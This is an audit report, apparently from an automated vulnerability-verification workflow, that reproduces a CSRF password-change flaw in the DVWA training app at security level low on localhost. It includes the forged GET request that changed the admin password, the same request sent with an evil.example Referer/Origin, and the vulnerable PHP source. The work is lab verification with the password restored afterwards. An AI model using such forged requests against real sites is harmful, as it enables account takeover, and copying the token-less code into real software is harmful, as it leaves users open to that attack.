# H5 Independent Audit — CSRF password change

**Hypothesis:** The password-change form at `vulnerabilities/csrf/` accepts GET parameters with no anti-CSRF token, so a forged cross-origin request can change the victim's password.

**Class:** csrf  
**Location:** `vulnerabilities/csrf/`  
**Auditor method:** independent reproduction (no verifier evidence consulted)  
**Target:** `http://localhost:4280` (DVWA, security level **low**)  
**Auth:** admin / password  

## Success criterion (auditor-defined)

1. Live form uses GET and has no anti-CSRF token field.
2. A state-changing request that supplies only the victim session cookie + GET params (no `user_token` / CSRF field) returns "Password Changed."
3. The new password is actually accepted for login (proves real state change, not just a flash message).
4. Request still succeeds when sent with a foreign `Referer` / `Origin` (CSRF-like cross-site headers).

## Step 1 — Authenticate and confirm security low

Logged in via `login.php` with admin/password. Session cookie used for subsequent requests. Page footer showed `Security Level: low`.

## Step 2 — Inspect live form (own observation)

`GET http://localhost:4280/vulnerabilities/csrf/` while authenticated returned:

```html
<form action="#" method="GET">
New password:<br />
<input type="password" AUTOCOMPLETE="off" name="password_new"><br />
Confirm new password:<br />
<input type="password" AUTOCOMPLETE="off" name="password_conf"><br />
<br />
<input type="submit" value="Change" name="Change">
</form>
```

- Method: **GET**
- Fields: `password_new`, `password_conf`, `Change` only
- **No** hidden `user_token` / CSRF token field in the form body

## Step 3 — Forged password change (independent payload)

Marker password chosen for this audit only: `AuditH5_1785770981`

```http
GET /vulnerabilities/csrf/?password_new=AuditH5_1785770981&password_conf=AuditH5_1785770981&Change=Change HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<victim-session>; security=low
```

No `user_token` or other anti-CSRF parameter was included.

**Response (200):** body contained:

```html
<pre>Password Changed.</pre>
```

## Step 4 — Prove state change (login with new password)

- Login as `admin` / `AuditH5_1785770981` → **success** (`You have logged in as 'admin'`, landed on `index.php`).
- Login as `admin` / `password` (original) → **Login failed**.

This confirms the GET request actually updated the stored password for the session user, not just rendered a message.

## Step 5 — Cross-site style headers (restore + CSRF shape)

Using the session authenticated with the audit password, issued the same GET vector to restore `password`, deliberately setting attacker-site headers:

```http
GET /vulnerabilities/csrf/?password_new=password&password_conf=password&Change=Change HTTP/1.1
Host: localhost:4280
Cookie: PHPSESSID=<session>; security=low
Referer: http://evil.example:9999/attack.html
Origin: http://evil.example:9999
```

**Response (200):** `<pre>Password Changed.</pre>`

- Login as `admin` / `password` → success again.
- Login as `admin` / `AuditH5_1785770981` → Login failed.

Foreign Referer/Origin did not block the change. A browser-side attack page could therefore fire the same URL (e.g. via `<img src="...">` or navigation) while the victim holds a DVWA session cookie.

## Supporting source (read independently from `targets/dvwa/`)

`targets/dvwa/vulnerabilities/csrf/source/low.php` (security level low) processes password change solely from `$_GET['Change']`, `$_GET['password_new']`, `$_GET['password_conf']` with no token or origin check:

```php
if( isset( $_GET[ 'Change' ] ) ) {
	$pass_new  = $_GET[ 'password_new' ];
	$pass_conf = $_GET[ 'password_conf' ];
	// ... match check, then UPDATE users SET password ...
	$html .= "<pre>Password Changed.</pre>";
}
```

`index.php` only injects `tokenField()` for high/impossible levels — not low.

## Restoration

Admin password restored to `password` before ending the audit (verified by successful login).

## Verdict

**audited-confirmed.** Independently reproduced: at security low, the CSRF password-change endpoint accepts cookie-authenticated GET parameters with no anti-CSRF token, changes the password, and still succeeds under foreign Origin/Referer — enabling a classic cross-origin forged request to take over the account.
